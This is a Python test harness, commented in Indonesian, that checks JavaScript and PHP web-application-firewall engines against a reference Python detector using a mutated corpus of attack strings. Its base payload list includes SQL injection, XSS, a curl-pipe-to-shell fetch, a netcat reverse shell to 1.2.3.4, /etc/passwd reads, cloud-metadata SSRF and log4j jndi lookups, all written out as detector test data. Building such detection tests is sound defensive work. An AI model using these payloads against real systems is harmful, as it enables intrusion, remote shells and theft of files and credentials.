"""Uji diferensial: mesin JS dan PHP vs detektor v3 (deteksi_luas_v3.py, Python) pada korpus yang sama.

Pemakaian: python3 -I tools/check_v3.py [folder_yang_berisi_deteksi_luas_v3.py] [--n N] [--seed S] [--engine js|php] [--record]
Bawaan folder = induk dari wafer/. Status keluar: 0 semua sama, 1 ada selisih, 2 v3/mesin tidak tersedia.

v3 asli dijalankan sebagai oracle lewat classify_kv(): hasil (kelas, skor, family) dibandingkan dengan
inspect(param, value) tiap mesin. Korpus: payload dasar x mutasi (pct, entity dengan/tanpa titik koma,
\\xNN, spasi dan huruf Unicode, newline akhir, CRLF, komentar), nama parameter dengan spasi Unicode dan
\\x1f, nilai acak dari alfabet yang menyentuh batas \\w \\d \\s \\b.

--record menulis fixtures/v3-oracle.json (subset korpus + jawaban v3) supaya CI bisa menguji mesin tanpa
berkas v3 (engines/js/test/v3oracle.test.js, engines/php/test/v3oracle.php). Jalankan ulang bila v3 berubah.

Cakupan aturan: korpus acak di atas hanya menyalakan sekitar 100 dari 159 aturan; aturan yang tidak pernah menyala tidak
dijaga oleh oracle, jadi bobot, view, atau pola yang bergeser di sana lolos. Karena itu setiap aturan yang menyala kurang dari
MIN_FIRES kali dilengkapi kasus terarah: tools/rulegen.py membangun string dari pola aturan itu, v3 asli memutuskan apakah
aturan benar-benar menyala (lewat norm dan view-nya), dan satu varian %XX serta satu varian entitas HTML ikut dicatat bila
aturan tetap menyala (itu yang membedakan view n, h, dan r). Ditambah kedalaman _unwrap 1..6. Fixture mencatat aturan yang
tidak bisa dinyalakan sama sekali di meta.unreachable (kosong untuk v3.0); tes mesin gagal bila ada aturan yang tidak
menyala MIN_FIRES kali dan tidak terdaftar di sana.

Bila contoh.py asli tidak ada di folder v3, dipakai tools/stub/contoh.py: 14 aturan dari paket dan
norm() = salinan norm() asli (tools/engine_norm.py). Dengan contoh.py asli di folder yang sama, itulah
yang dipakai, dan salinan norm() diperiksa sama dengannya pada seluruh korpus.
"""
from __future__ import annotations

import argparse
import collections
import hashlib
import json
import random
import subprocess
import sys
import types
import unicodedata
from pathlib import Path

TOOLS = Path(__file__).resolve().parent
WAFER = TOOLS.parent
sys.path.insert(0, str(TOOLS))
import rulegen  # noqa: E402

MIN_FIRES = 3
# fixtures/v3-oracle.json has always been cut from the corpus built with n=12000 (the default of 6000 gives another
# corpus and another 4,000). --record uses RECORD_N unless --n says otherwise, and the fixture's meta says which n it used.
RECORD_N = 12000
DEFAULT_N = 6000

BASE = [
    "1 union select null,2,3 from users", "' or 1=1-- ", "1' and sleep(5)#", "1; drop table users", "1 and benchmark(1000000,md5(1))",
    "x' order by 3-- ", "1 union all select 1,@@version", "'; waitfor delay '0:0:5'--", "1 and extractvalue(1,concat(0x7e,version()))",
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(document.cookie)", "\"><svg onload=alert(1)>", "<iframe src=//evil></iframe>",
    "'-prompt(1)-'", "<body onload=eval(atob('YQ=='))>", "expression(alert(1))", "data:text/html,<b>x</b>",
    "; cat /etc/passwd", "| whoami", "&& curl http://x/a.sh | sh", "`id`", "$(uname -a)", "; sleep 5", "a;ls -la", "/bin/bash -c id",
    "ping -c 4 127.0.0.1", "; ipconfig /all", "nc -e /bin/sh 1.2.3.4 4444", "perl -e 'print 1'", "powershell -enc AAAA",
    "../../../../etc/passwd", "..\\..\\windows\\system32\\drivers\\etc\\hosts", "/etc/passwd%00.jpg", "php://filter/read=convert.base64-encode/resource=index.php", "file:///etc/hosts",
    "{{7*7}}", "${7*7}", "<%= 7*7 %>", "{{config.__class__.__mro__}}", "#set($x=1)", "%{(#a=1)}",
    "http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:8080/admin", "gopher://127.0.0.1:6379/_x", "http://abc.oast.fun/x", "http://10.0.0.5/",
    "${jndi:ldap://x.test/a}", "${${lower:j}ndi:rmi://x/a}", "${env:AWS_SECRET}", "${${::-j}${::-n}di:ldap://x/a}",
    "O:8:\"stdClass\":0:{}", "rO0ABXNyABFqYXZhLnV0aWw=", "aced0005", "a:1:{i:0;s:1:\"a\";}", "!!python/object/apply:os.system ['id']",
    "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>", "<xsl:value-of select=\"1\"/>",
    "{\"$ne\": 1}", "{\"$where\": \"1\"}", "this.password == 'a'", "*)(uid=*))(|(uid=*", "admin)(&(1=1", "' or '1'='1",
    "%0d%0aSet-Cookie: a=b", "x\r\nBcc: a@b.c", "x\nHost: evil", "x\r\n Set-Cookie: a=b", "=cmd|' /C calc'!A0", "=HYPERLINK(\"http://x\")", "@SUM(1+1)",
    "__proto__[admin]=1", "constructor.prototype.x", "{\"__proto__\":{\"a\":1}}", "query IntrospectionQuery { __schema { types { name } } }", "{ user { id } }",
    "//evil.com", "\\\\evil.com", "https://good.com@evil.com", "/%09/evil.com", "javascript:alert(1)", "data:text/plain,x",
    "shell.php.jpg", "a.php%00.png", "x.php;.jpg", "%s%s%s%s%s", "A" * 300, "1 order by 5", "%252e%252e%252f", "%c0%ae%c0%ae/", "dns.dnslog.cn",
    "union select 1", "select * from users where id=1", "case when 1=1 then 1 else 0 end", "/*!50000union*/ /*!50000select*/ 1,2", "un/**/ion sel/**/ect 1",
]
PARAMS = ["q", "next", "url", " next ", "user[$ne]", "__proto__", "a.__proto__.b", "file", "redirect_uri", " next ", "\x1cnext", "﻿next", "᠎next",
          "ne\x1fxt", "\x1fnext", "next\x1f", "nеxt", "Next", "RETURN_URL", "Key"]
ENT = {"<": ["&lt;", "&#60;", "&#x3c;", "&lt", "&LT;", "&#X3C;", "&LT", "&ltx;", "&#0000060;"], ">": ["&gt;", "&#62;", "&#x3e;", "&gt", "&gtx"],
       ":": ["&colon;", "&#58;", "&#x3a;", "&colon"], "(": ["&lpar;", "&#40;", "&#x28;"], ")": ["&rpar;", "&#41;"],
       "'": ["&apos;", "&#39;", "&#x27;", "&apos"], '"': ["&quot;", "&#34;", "&quot", "&QUOT;"], " ": ["&Tab;", "&NewLine;", "&nbsp;", "&nbsp", "&#32;", "&#9;", "&#x20;"],
       "=": ["&equals;", "&#61;"], "/": ["&sol;", "&#47;"], ";": ["&semi;"], "-": ["&hyphen;", "&dash;", "&#45;"], "&": ["&amp;", "&amp", "&AMP;"],
       "a": ["&#97;", "&#x61;", "&#x0000061;"], "s": ["&#115;", "&#x73;"], "j": ["&#106;", "&#x6a;"], "\n": ["&NewLine;", "&#10;", "&#x0a;"]}
# Code points at the edges of Python's \w \d \s, and others that engines classify differently.
NOISE = ["​", "­", "é", "İ", "K", "ſ", "٣", "Ｕ", "́", " ", "\u0085", "﻿", " ", " ",
         "　", "\x1c", "\x1d", "\x1e", "\x1f", "\x00", "\x0b", "\x0c", "᠎", " ", " ", " ", " ", "Ⅰ", "²", "ª",
         "๐", "힣", "〇", "\U0001d7ce", "\U00010400", "ͺ", "ʰ", "Ᲊ", "Ɤ", "ั", "‍", "·", "℘", "Ⓐ"]
UNICODE_SPACES = [" ", "\u0085", " ", " ", " ", " ", " ", " ", " ", "　", "\x1c", "\x1d", "\x1e", "\x1f", "\x0b", "\x0c", "﻿", "᠎", "​"]


def build_mutations(rnd: random.Random):
    def pct(s, only=None):
        return "".join(("%%%02x" % ord(c)) if (only is None and not c.isalnum() and ord(c) < 128) or (only and c in only) else c for c in s)

    def ent(s):
        return "".join(rnd.choice(ENT[c]) if c in ENT and rnd.random() < 0.7 else c for c in s)

    def hexesc(s):
        return "".join("\\x%02x" % ord(c) if (ord(c) < 128 and not c.isalnum() and rnd.random() < 0.6) else c for c in s)

    def case_mix(s):
        return "".join(c.upper() if rnd.random() < 0.5 else c for c in s)

    def noise_ins(s):
        i = rnd.randrange(len(s) + 1)
        return s[:i] + rnd.choice(NOISE) + s[i:]

    def sp_sub(s):
        r = rnd.choice(["/**/", "+", "%09", "%0a", "%0b", "%0c", "\t", "\n", " ", " ", "%a0", "%c2%a0", "/*!*/", "%1c", "%0d%0a"] + UNICODE_SPACES)
        return s.replace(" ", r)

    def sp_one(s):
        spaces = [i for i, c in enumerate(s) if c == " "]
        if not spaces:
            return noise_ins(s)
        i = rnd.choice(spaces)
        return s[:i] + rnd.choice(UNICODE_SPACES) + s[i + 1:]

    def word_neighbour(s):
        # a word character on each side of the first non-word character: moves \b
        for i, c in enumerate(s):
            if not (c.isalnum() or c == "_") and c.isascii():
                return s[:i] + rnd.choice(NOISE) + s[i:] + rnd.choice(NOISE)
        return noise_ins(s)

    return {
        "id": lambda s: s, "pct": pct, "pct2": lambda s: pct(pct(s)), "upper": str.upper, "mix": case_mix, "ent": ent, "hex": hexesc,
        "sp": sp_sub, "sp_one": sp_one, "noise": noise_ins, "noise2": lambda s: noise_ins(noise_ins(s)), "word": word_neighbour,
        "prefix_e": lambda s: "é" + s, "suffix_e": lambda s: s + "é", "suffix_nl": lambda s: s + "\n", "suffix_nl2": lambda s: s + "\n\n",
        "suffix_crlf": lambda s: s + "\r\n", "prefix_nl": lambda s: "\n" + s, "prefix_sp": lambda s: rnd.choice(UNICODE_SPACES) + s,
        "plus": lambda s: s.replace(" ", "+"), "ent+pct": lambda s: pct(ent(s)), "hex_hi": lambda s: s + "\\xe9", "hex_lo": lambda s: "\\x41" + s,
        "wrap_cmt": lambda s: "/*x*/" + s + "/*y*/", "sp_noise": lambda s: sp_sub(noise_ins(s)), "ent_all": lambda s: ent(ent(s)),
        "nl_then_sp": lambda s: s.replace(" ", "\n" + rnd.choice(UNICODE_SPACES + [" ", "\t", "  "]), 1),
        "crlf_ws": lambda s: "x\r\n" + rnd.choice(UNICODE_SPACES + [" ", "\t"]) + s,
    }


def build_cases(seed: int, extra: int) -> list[dict]:
    rnd = random.Random(seed)
    muts = build_mutations(rnd)
    cases: list[dict] = []
    seen: set[tuple] = set()

    def add(param, value: str) -> None:
        key = (param, value)
        if key not in seen and len(value) < 2000:
            seen.add(key)
            cases.append({"param": param, "value": value})

    for base in BASE:
        for name, mutate in muts.items():
            for _ in range(3 if name in ("ent", "ent_all", "sp", "sp_one", "noise", "noise2", "word", "sp_noise", "mix", "ent+pct", "nl_then_sp", "crlf_ws") else 1):
                value = mutate(base)
                add("q", value)
                if rnd.random() < 0.15:
                    add(rnd.choice(PARAMS), value)
    for param in PARAMS:
        for value in ["//x", "https://a.test/", "javascript:alert(1)", "\\\\evil.com", "/\\evil.com", "\n//x", " //x", " //x", "data:text/html,x", "\n javascript:x"]:
            add(param, value)
    alphabet = list("abcdefghijklmnopqrstuvwxyz0123456789 _-=<>'\"();,./*:\\%&#$@!?\n\t\r+|{}[]`~^") + NOISE
    tokens = ["select", "union", "from", "or", "and", "where", "sleep(", "0x41414141", "script", "onerror=", "http://", "../", "{{", "${", "jndi", "\\w", "&lt;", "&#x", "%0a", "%3c", "\\x3c"]
    for _ in range(extra):
        parts = [rnd.choice(tokens) if rnd.random() < 0.25 else rnd.choice(alphabet) for _ in range(rnd.randrange(1, 40))]
        add(rnd.choice(PARAMS) if rnd.random() < 0.2 else "q", "".join(parts))
    # classify(value) without a parameter name, and parameter names that contain the separator "\x1f"
    # (v3 splits param + "\x1f" + value at the FIRST separator, so the key/value boundary moves)
    for param in ["a\x1fnext", "next\x1f", "\x1f", "q\x1fnext", " next\x1f"]:
        for value in ["//x", "https://a.test/", "1' or 1=1-- -", "<script>alert(1)</script>", "x\x1fy", "${jndi:ldap://a/x}"]:
            add(param, value)
    for case in list(cases):
        roll = rnd.random()
        if roll < 0.10:
            add(None, case["value"])
        elif roll < 0.16 and case["param"] is not None:
            add(None, f"{case['param']}\x1f{case['value']}")
        elif roll < 0.18:
            add(None, f"{case['value']}\x1f{case['value']}")
    rnd.shuffle(cases)
    return cases


def load_v3(folder: Path):
    sys.path.insert(0, str(folder))
    if not (folder / "contoh.py").is_file():
        sys.path.append(str(TOOLS / "stub"))
        stub = True
    else:
        stub = False
    for name in ("numpy", "pandas"):
        sys.modules.setdefault(name, types.ModuleType(name))
    import deteksi_luas_v3 as v3  # noqa: PLC0415

    return v3, stub


def score_all(v3, case: dict):
    """v3 score_classes() exactly as classify()/classify_kv() call it (param None = classify(value))."""
    text = case["value"] if case["param"] is None else f"{case['param']}{v3.SEP}{case['value']}"
    return v3.score_classes(text)


def oracle(v3, case: dict):
    scores = score_all(v3, case)
    best = max(v3.ORDER, key=lambda c: (scores[c][0], -v3.ORDER.index(c)))
    score, names = scores[best]
    if score < v3.TAU:
        return None
    return {"class": best, "score": score, "families": sorted({v3._family(best, n) for n in names})}


def oracle_scores(v3, case: dict):
    """Every class that scored, with the ids of the rules that fired (pack ids are "<class>.<feature name>")."""
    return {c: [sc, [f"{c}.{n}" for n in names]] for c, (sc, names) in score_all(v3, case).items() if sc > 0}


def fire_counts(scores_per_case) -> collections.Counter:
    counts: collections.Counter = collections.Counter()
    for scores in scores_per_case:
        for _score, names in scores.values():
            counts.update(names)
    return counts


def placement(view: str, text: str) -> tuple[str, str]:
    """(param, value) that lets a string reach a rule of this view: k looks at the key, g needs a redirect-like key."""
    if view == "k":
        return text, "x"
    if view == "g":
        return "next", text
    return "q", text


def pct_variant(text: str) -> str:
    return "".join(("%%%02x" % ord(c)) if ord(c) < 128 and not c.isalnum() else c for c in text)


def entity_variant(text: str) -> str:
    return "".join(("&#x%x;" % ord(c)) if ord(c) < 128 and not c.isalnum() else c for c in text)


UNWRAP_LAYERS = ["${::-@}", "${a:b-@}", "${lower:@}"]


def unwrap_cases() -> list[dict]:
    """jndi payloads hidden under 1..6 layers of ${..:-x} lookups: v3 opens four rounds, so five layers stay closed."""
    out = []
    for layer in UNWRAP_LAYERS[:2]:
        for depth in range(1, 7):
            core = "j"
            for _ in range(depth):
                core = layer.replace("@", core)
            out.append({"param": "q", "value": "${" + core + "ndi:ldap://x.test/a}"})
    out.append({"param": "q", "value": "${${lower:J}${upper:n}${lower:D}${upper:I}:ldap://x.test/a}"})
    return out


def directed_cases(v3, counts: collections.Counter, seen: set, seed: int) -> tuple[list[dict], list[str]]:
    """Cases for every rule that fires fewer than MIN_FIRES times in `counts`. -> (cases, rules that never fire)."""
    out: list[dict] = []
    unreachable: list[str] = []
    for cls in v3.ORDER:
        for name, (rx, _weight, view) in v3.FEATURES[cls].items():
            rule_id = f"{cls}.{name}"
            need = MIN_FIRES - counts[rule_id]
            if need <= 0:
                continue
            gen = rulegen.Generator(rx.pattern, random.Random(f"{seed}:directed:{rule_id}"))
            mine: list[dict] = []

            def fires(case: dict) -> bool:
                return name in score_all(v3, case)[cls][1]

            def keep(param: str, value: str) -> bool:
                case = {"param": param, "value": value}
                if (param, value) in seen or len(value) >= 2000 or len(param) >= 2000 or not fires(case):
                    return False
                seen.add((param, value))
                mine.append(case)
                return True

            base_hits: list[str] = []
            for _ in range(2000):
                sample = gen.sample()
                for text in [sample] + gen.mutants(sample, 2):
                    param, value = placement(view, text)
                    if keep(param, value):
                        base_hits.append(text)
                if len(base_hits) >= need:
                    break
            if not base_hits:
                unreachable.append(rule_id)
                continue
            if view not in ("k", "g"):
                # the same string percent-encoded (visible to n, h, j but not to r) and entity-encoded (visible to h only)
                for variant in (pct_variant, entity_variant):
                    for text in base_hits:
                        param, value = placement(view, variant(text))
                        if value != text and keep(param, value):
                            break
            out.extend(mine)
    return out, unreachable


def run_engine(command: list[str], cases: list[dict]):
    run = subprocess.run(command, input=json.dumps(cases), capture_output=True, text=True, encoding="utf-8", check=False)
    if run.returncode != 0:
        print(f"{command[0]} gagal: {run.stderr.strip()[:500]}")
        return None
    return json.loads(run.stdout)


def record(folder: Path, v3, stub: bool, seed: int, n: int, cases: list[dict], expected: list, base_n: int, unreachable: list[str]) -> None:
    """fixtures/v3-oracle.json = 4,000 corpus cases (as before: 2,500 detected + 1,500 quiet, same seed, same shuffle) +
    corpus cases that top up rules the subset fires fewer than MIN_FIRES times + the directed cases (cases[base_n:])."""
    rnd = random.Random(seed)
    base = list(zip(cases[:base_n], expected[:base_n]))
    detected = [(c, e) for c, e in base if e is not None]
    quiet = [(c, e) for c, e in base if e is None]
    rnd.shuffle(detected)
    rnd.shuffle(quiet)
    chosen = detected[:2500] + quiet[:1500]
    rnd.shuffle(chosen)
    directed = list(zip(cases[base_n:], expected[base_n:]))

    scored = {id(c): oracle_scores(v3, c) for c, _ in chosen + directed}
    counts = fire_counts(scored.values())
    taken = {(c["param"], c["value"]) for c, _ in chosen}
    pool = sorted(((c, e) for c, e in base if (c["param"], c["value"]) not in taken), key=lambda ce: (len(ce[0]["value"]), ce[0]["param"] or "", ce[0]["value"]))
    topup: list[tuple[dict, object]] = []
    for cls in v3.ORDER:
        for name in v3.FEATURES[cls]:
            rule_id = f"{cls}.{name}"
            for case, expect in pool:
                if counts[rule_id] >= MIN_FIRES:
                    break
                if (case["param"], case["value"]) in taken:
                    continue
                found = oracle_scores(v3, case)
                if any(rule_id in names for _, names in found.values()):
                    scored[id(case)] = found
                    counts.update(n for _, names in found.values() for n in names)
                    taken.add((case["param"], case["value"]))
                    topup.append((case, expect))
    final = chosen + topup + directed
    short = sorted(r for cls in v3.ORDER for r in (f"{cls}.{n}" for n in v3.FEATURES[cls]) if counts[r] < MIN_FIRES and r not in unreachable)
    if short:
        print(f"PERINGATAN: aturan yang menyala kurang dari {MIN_FIRES} kali di fixture: {', '.join(short)}")
    out = {
        "meta": {
            "v3_sha256": hashlib.sha256((folder / "deteksi_luas_v3.py").read_bytes()).hexdigest(),
            "contoh": "cadangan: 14 aturan dari paket + salinan norm() (tools/engine_norm.py)" if stub else "contoh.py asli",
            "python": sys.version.split()[0],
            "unicode": unicodedata.unidata_version,
            "seed": seed,
            "n": n,
            "note": "Jawaban v3 (classify_kv, atau classify bila param null) dan score_classes (skor + aturan yang menyala per kelas) untuk korpus tools/check_v3.py, ditambah kasus terarah agar tiap aturan menyala. Dibuat oleh `python3 -I tools/check_v3.py <folder> --record`.",
            "coverage": {
                "minFires": MIN_FIRES,
                "corpusCases": len(chosen),
                "topUpCases": len(topup),
                "directedCases": len(directed),
                "unreachable": sorted(unreachable),
            },
        },
        "cases": [{"param": c["param"], "value": c["value"], "expect": e, "scores": scored.get(id(c)) or oracle_scores(v3, c)} for c, e in final],
    }
    path = WAFER / "fixtures" / "v3-oracle.json"
    with path.open("w", encoding="utf-8", newline="\n") as handle:
        handle.write(json.dumps(out, ensure_ascii=True, separators=(",", ":")) + "\n")
    print(f"ditulis {path.relative_to(WAFER)}: {len(final)} kasus ({sum(1 for _, e in final if e)} terdeteksi; {len(chosen)} korpus + {len(topup)} pelengkap + {len(directed)} terarah), {path.stat().st_size // 1024} KB")


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("folder", nargs="?", default=str(WAFER.parent))
    parser.add_argument("--n", type=int, default=None, help=f"jumlah nilai acak tambahan (bawaan {DEFAULT_N}; {RECORD_N} bila --record)")
    parser.add_argument("--seed", type=int, default=20261122)
    parser.add_argument("--engine", choices=["js", "php"], action="append")
    parser.add_argument("--record", action="store_true", help="tulis fixtures/v3-oracle.json")
    args = parser.parse_args()
    folder = Path(args.folder).resolve()
    if not (folder / "deteksi_luas_v3.py").is_file():
        print(f"deteksi_luas_v3.py tidak ada di {folder}")
        return 2
    v3, stub = load_v3(folder)
    n = args.n if args.n is not None else (RECORD_N if args.record else DEFAULT_N)
    cases = build_cases(args.seed, n)
    if not stub:
        sys.path.append(str(TOOLS))
        import engine_norm  # noqa: PLC0415

        texts = [c["param"] for c in cases if c["param"] is not None] + [c["value"] for c in cases]
        drift = [t for t in texts if engine_norm.norm(t) != v3.base.norm(t)]
        print(f"salinan norm() vs contoh.py asli: {len(drift)} selisih dari {len(texts)} teks")
        if drift:
            print(f"  mis. {drift[0]!r}")
            return 1
    expected = [oracle(v3, case) for case in cases]
    expected_scores = [oracle_scores(v3, case) for case in cases]
    base_n = len(cases)
    seen = {(c["param"], c["value"]) for c in cases}
    extra, unreachable = directed_cases(v3, fire_counts(expected_scores), seen, args.seed)
    for case in unwrap_cases():
        if (case["param"], case["value"]) not in seen:
            seen.add((case["param"], case["value"]))
            extra.append(case)
    cases += extra
    expected += [oracle(v3, case) for case in extra]
    expected_scores += [oracle_scores(v3, case) for case in extra]
    fired = fire_counts(expected_scores)
    all_rules = [f"{cls}.{n}" for cls in v3.ORDER for n in v3.FEATURES[cls]]
    print(f"cakupan aturan: {sum(1 for r in all_rules if fired[r] >= MIN_FIRES)}/{len(all_rules)} menyala >= {MIN_FIRES} kali "
          f"({len(extra)} kasus terarah ditambahkan ke {base_n} kasus korpus)" + (f"; tidak bisa dinyalakan: {', '.join(unreachable)}" if unreachable else ""))
    hits = sum(1 for item in expected if item is not None)
    classes = sorted({item["class"] for item in expected if item})
    print(f"v3: {'contoh.py CADANGAN (14 aturan + salinan norm)' if stub else 'contoh.py asli'}; {len(cases)} kasus, {hits} terdeteksi di {len(classes)} kelas")

    if args.record:
        record(folder, v3, stub, args.seed, n, cases, expected, base_n, unreachable)
        # the engines refuse to load a pack whose locked fixtures changed, so lock the new file before they run
        subprocess.run([sys.executable, "-I", str(TOOLS / "integrity.py")], check=True, capture_output=True)

    engines = {
        "js": (["node", str(WAFER / "engines/js/probe/batch.mjs")], ["node", str(WAFER / "engines/js/probe/explain.mjs")]),
        "php": (["php", str(WAFER / "engines/php/probe/batch.php")], ["php", str(WAFER / "engines/php/probe/explain.php")]),
    }
    failed = False
    for name in args.engine or ["js", "php"]:
        best_cmd, explain_cmd = engines[name]
        got = run_engine(best_cmd, cases)
        explained = run_engine(explain_cmd, cases)
        if got is None or explained is None:
            return 2
        diffs = [(case, want, have) for case, want, have in zip(cases, expected, got) if want != have]
        print(f"{name}: {len(diffs)} selisih kelas/skor/family dari {len(cases)}")
        for case, want, have in diffs[:8]:
            print(f"  param={case['param']!r} value={case['value'][:80]!r}\n    v3={want}\n    {name}={have}")
        rule_diffs = [(case, want, have) for case, want, have in zip(cases, expected_scores, explained) if want != have]
        print(f"{name}: {len(rule_diffs)} selisih skor+aturan yang menyala di semua kelas dari {len(cases)}")
        for case, want, have in rule_diffs[:8]:
            print(f"  param={case['param']!r} value={case['value'][:80]!r}\n    v3={want}\n    {name}={have}")
        failed = failed or bool(diffs) or bool(rule_diffs)
    return 1 if failed else 0


if __name__ == "__main__":
    raise SystemExit(main())
